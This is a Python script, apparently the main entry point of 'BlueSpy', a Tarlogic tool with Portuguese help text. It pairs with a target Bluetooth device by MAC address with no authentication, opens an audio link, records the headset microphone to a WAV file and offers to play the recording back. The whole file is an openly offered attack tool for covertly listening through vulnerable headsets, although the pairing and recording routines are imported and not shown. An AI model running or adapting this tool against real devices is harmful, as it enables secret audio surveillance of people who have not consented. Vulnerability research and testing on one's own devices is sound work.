#!/usr/bin/env python3

import argparse
import time
from interface import bcolors, color_print, log_info, log_warn, input_yn
from core import connect, BluezTarget, BluezAddressType, pair, record, playback

def main():
    # Banner
    color_print(bcolors.HEADER, "░█▀▄░█░░░█░█░█▀▀░█▀▀░█▀█░█░█░")
    color_print(bcolors.HEADER, "░█▀▄░█░░░█░█░█▀▀░▀▀█░█▀▀░░█░░")
    color_print(bcolors.HEADER, "░▀▀░░▀▀▀░▀▀▀░▀▀▀░▀▀▀░▀░░░░▀░░")
    color_print(bcolors.HEADER, "░▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀░")
    print(f"Bluetooth audio recording tool by {bcolors.HEADER}Tarlogic{bcolors.ENDC} (updated for 2026)")

    # Argumentos
    parser = argparse.ArgumentParser(
        prog="BlueSpy",
        description="Tenta parear, conectar e gravar áudio de dispositivo Bluetooth sem interação do usuário",
    )
    parser.add_argument(
        "-a", "--target-address",
        help="Endereço MAC do dispositivo alvo (ex: AA:BB:CC:DD:EE:FF)",
        required=True,
        dest="address",
    )
    parser.add_argument(
        "-t", "--target-address-type",
        help="Tipo de endereço MAC",
        dest="address_type",
        type=lambda t: BluezAddressType[t],
        choices=list(BluezAddressType),
        default=BluezAddressType.BR_EDR,
    )
    parser.add_argument(
        "-f", "--file",
        "-o", "--outfile",  # Adicionado alias -o para compatibilidade com seu teste
        help="Arquivo para salvar o áudio gravado (WAV)",
        dest="outfile",
        default="recording.wav",
    )
    parser.add_argument(
        "-s", "--sink",
        help="Sink de áudio para playback (ex: nome via pactl list sinks short)",
        dest="sink",
        default="alsa_output.pci-0000_00_05.0.analog-stereo",  # Default genérico; ajuste se precisar
    )
    parser.add_argument(
        "-v", "--verbose",
        help="Mostra saída detalhada",
        dest="verbose",
        action="store_true",
    )
    args = parser.parse_args()

    # Cria o target
    target = BluezTarget(args.address, args.address_type)

    log_info(f"Tentando parear sem autenticação com {args.address}...")
    paired = pair(target, verbose=args.verbose)
    if not paired:
        log_warn("Falha no pairing. O dispositivo provavelmente não é vulnerável ou exige interação.")
        return

    log_info("Dispositivo vulnerável detectado! Par pairing bem-sucedido.")

    time.sleep(1.5)

    log_info("Estabelecendo conexão de áudio...")
    connected = connect(target, verbose=args.verbose)
    if not connected:
        log_warn("Falha na conexão. Verifique se o dispositivo está próximo e no modo pairing.")
        return

    time.sleep(4)  # Delay extra para estabilidade em BlueZ/PipeWire recentes

    log_info(f"Iniciando gravação de áudio para '{args.outfile}'...")
    log_warn("GRAVANDO! Fale no microfone do headset. Ctrl+C para parar.")
    try:
        record(target, outfile=args.outfile, verbose=args.verbose)
    except KeyboardInterrupt:
        log_info("Gravação interrompida pelo usuário.")
    except Exception as e:
        log_warn(f"Erro durante gravação: {e}")

    log_info(f"Gravação salva em \"{args.outfile}\"")
    
    play_back = input_yn("Reproduzir o áudio gravado agora?")
    if play_back:
        log_info(f"Reproduzindo em sink '{args.sink}'...")
        playback(args.sink, args.outfile, verbose=args.verbose)

    log_info("Finalizando...")

if __name__ == "__main__":
    main()
